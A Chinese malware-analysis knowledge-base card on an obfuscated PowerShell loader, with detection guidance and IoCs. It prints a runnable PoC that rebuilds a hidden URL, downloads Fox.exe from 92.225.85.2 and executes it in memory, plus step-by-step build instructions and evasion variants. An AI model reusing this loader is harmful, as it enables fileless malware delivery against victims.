---
id: code-analysis-reverse-obfuscation-powershell-string-insert-replace-webclient-assembly-load
title: PowerShell 字符串插入固定串 + Replace 还原 URL：WebClient.DownloadData 下载 .NET 程序集后 Assembly.Load/EntryPoint.Invoke 内存执行
type: scenario
domain: code-analysis
path: code-analysis/reverse/obfuscation
technique: powershell-string-insert-replace-assembly-load-invoke
tags:
- powershell
- obfuscation
- dotnet
- assembly-load
- fileless
- loader
- malware-analysis
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1036
  verified_at: '2026-12-10T08:54:45+08:00'
  notes: 已对照原文核对：svPs2 插入/Replace 还原 URL、WebClient.DownloadData、Assembly.Load、EntryPoint.Invoke 与图01脚本一致；图08 显示 k.exe 实际自 92.255.85.2 下载，卡内已注明两处 IP 不一致；dedup 最高分候选为红队视角同链工具卡，独立成卡成立；未验证：恶意样本未实际运行
url: /docs/code-analysis/reverse/obfuscation/code-analysis-reverse-obfuscation-powershell-string-insert-replace-webclient-assembly-load/
draft: false
kb_aliases:
- svPs2 混淆
- Replace 还原 URL
- WebClient.DownloadData
- Assembly Load EntryPoint Invoke
- PowerShell 无文件加载 .NET
- PowerShell 反射加载恶意程序集
---

## 一句话结论

一个 PowerShell 恶意脚本把真实 URL 的每个字符之间都插入固定串 `svPs2`，运行时用 `"...".Replace("svPs2","")` 拼回 `http://92.225.85.2/Fox.exe`，再 `WebClient.DownloadData` 下载二进制、`[System.Reflection.Assembly]::Load($bytes)` 把下载内容当作 .NET 程序集加载、取 `EntryPoint` 并 `Invoke($null,@())` 执行——全程无文件落盘，脚本本身只暴露一串"看似随机"的字符串，规避按明文 URL/PE 特征的静态检测。

## 原理

- **字符串插入式混淆**：脚本原文形如
  `"svPs2hsvPs2tsvPs2tsvPs2psvPs2://svPs29svPs22svPs2.svPs22svPs25svPs25svPs2.svPs28svPs25svPs2.svPs22svPs2/svPs2FsvPs2osvPs2xsvPs2.svPs2esvPs2xsvPs2esvPs2".Replace("svPs2","")`；
  固定串被插在**每一个字符之间**（包括 `://`、`.`、`/` 前后），`Replace` 一次删除全部后得到 `http://92.225.85.2/Fox.exe`。这种"插入-删除"比常见的拼接/编码更不容易被关键词规则命中，且可对任意 URL/命令做同样处理。
- **下载**：`New-Object System.Net.WebClient` + `DownloadData(url)` 返回字节数组；PowerShell 内置 .NET，无需额外依赖，也不写磁盘。
- **内存加载与执行**：`[System.Reflection.Assembly]::Load($bytes)` 将字节数组按 .NET 程序集加载到当前 PowerShell 进程的内存中；`$asm.EntryPoint` 取得入口方法，`Invoke($null, @())` 以空参数执行——即"无文件"运行下载的 .NET 载荷（本样本为 `Fox.exe`）。
- **为什么有效**：静态扫描只看脚本文本，URL 被固定串打散、载荷不在磁盘；执行发生在 PowerShell 进程内，进程名与父进程往往是合法管理/办公软件，边界上只留下一次 HTTP 下载。
- **完整链位置**：该脚本是攻击链的第一跳；下载的 `Fox.exe`（.NET、伪装 PDF 图标、控制流/字符串/类型混淆）再从同一服务器获取后续载荷（样本为 `k.exe`，表现接近 AsyncRAT：延迟 3 秒、AES 配置解密、互斥体、阻止休眠、随机 3-10 秒心跳重连）。

## 触发条件

- 受害机可执行 PowerShell（或被钓鱼文档/LNK/命令行诱导执行 `powershell -file/-enc` 等）。
- 出网可达载荷服务器（样本 `http://92.225.85.2/Fox.exe`；原文另处把 C2 写作 `92.255.85.2:4372`，两处 IP 不一致，使用 IoC 前需核实）。
- PowerShell 的 AMSI/脚本块日志未被拦截或未开启；.NET 程序集加载行为未被 EDR 规则阻断。
- 下载内容为合法 .NET 程序集（Assembly.Load 只接受 PE/.NET 格式）。

## 利用步骤

1. 把真实 URL 的每个字符之间插入固定标记串（如 `svPs2`），生成混淆后的字符串字面量。
2. 脚本中以 `New-Object System.Net.WebClient` 创建下载器，`$url = "<混淆串>".Replace("<标记串>","")` 还原 URL。
3. `$bytes = $wc.DownloadData($url)` 取回载荷字节。
4. `$asm = [System.Reflection.Assembly]::Load($bytes)`；`$ep = $asm.EntryPoint`；`$ep.Invoke($null,@())` 执行入口方法。
5. 载荷（Fox.exe）继续从远程下载后续组件（k.exe）并进入远控/持久化逻辑；分析时按网络与内存证据串联整条链。

## PoC

```powershell
# 文章样本（等价还原）：插入固定串 svPs2 后再 Replace 还原 URL
$wc = New-Object System.Net.WebClient
$url = "svPs2hsvPs2tsvPs2tsvPs2psvPs2://svPs29svPs22svPs2.svPs22svPs25svPs25svPs2.svPs28svPs25svPs2.svPs22svPs2/svPs2FsvPs2osvPs2xsvPs2.svPs2esvPs2xsvPs2esvPs2".Replace("svPs2","")
# 还原结果：http://92.225.85.2/Fox.exe
$bytes = $wc.DownloadData($url)
$asm = [System.Reflection.Assembly]::Load($bytes)
$asm.EntryPoint.Invoke($null, @())
```

```text
样本链 IoC（原文口径）：
- 第一跳：混淆 PowerShell 脚本 → http://92.225.85.2/Fox.exe（.NET、PDF 图标伪装、控制流/字符串/类型混淆）
- 第二跳：Fox.exe → 92.225.85.2 下载 k.exe（.NET，2025-03-25 编译）
- k.exe：延迟启动、AES 配置解密、互斥体、阻止休眠、LastAct 线程 + 随机 3-10s 心跳重连；
  原文 C2 写作 92.255.85.2:4372（与 92.225.85.2 不一致，需核实）
```

## 变体与关联

- 关联：其他 PowerShell 加载器/混淆——[[code-analysis-reverse-obfuscation-powershell-aes-ecb-zeros-gzip-loader]]（AES-ECB+零填充+gzip 解出 loader）、[[code-analysis-reverse-obfuscation-vbe-powershell-dotnet-layered-sample]]（VBE 编码 + 多层 .NET）、[[code-analysis-reverse-obfuscation-txt-fragment-keyword-reflection-assembly]]（文本分片 + 反射加载）、[[code-analysis-reverse-windows-powershell-polynomial-xor-decrypt-assembly-load-reflect]]（多项式 XOR + Assembly.Load + 反射调用）。
- 关联：下游 .NET 远控/AsyncRAT 行为——[[code-analysis-reverse-windows-asyncrat-string-decrypt-mutex-tls-c2]]、[[code-analysis-reverse-windows-asyncrat-family-config-pbkdf2-salt-decrypt]]。
- 变体：插入标记可换成任意串/多个标记；还原可换成 `-replace` 正则、`-split/-join`、字符串反转、字符码表；下载器可换 `Invoke-WebRequest`/`Start-BitsTransfer`；加载可换 `[Reflection.Assembly]::LoadFrom`/`LoadFile`、`Add-Type`、反射调用 Main/自定义方法。
- 边界：Assembly.Load 只接受 .NET 程序集；若 AMSI/脚本块日志开启或执行策略/受限语言模式拦截 .NET 类型调用，链条被阻断。

## 检测与防御

- 检测：PowerShell 脚本块日志/事件 4104 中出现 `Replace(`、`DownloadData`、`Assembly]::Load`、`EntryPoint`、`Invoke(` 组合；大量重复固定子串的"乱码"字符串字面量；网络侧 PowerShell 进程发起对陌生 IP 的 HTTP 下载。
- 检测：AMSI 对下载字节的扫描结果；进程内出现非磁盘来源的 .NET 程序集加载（ETW Microsoft-Windows-DotNETRuntime 的 AssemblyLoad 事件）与随后子载荷下载。
- 防御：开启 PowerShell 脚本块日志与 AMSI、启用约束语言模式（ConstrainedLanguage）/应用控制（WDAC）；限制 PowerShell 出网；邮件与下载网关拦截带宏/脚本的附件；对 `92.225.85.2`、`92.255.85.2:4372` 等 IoC 做情报布控。
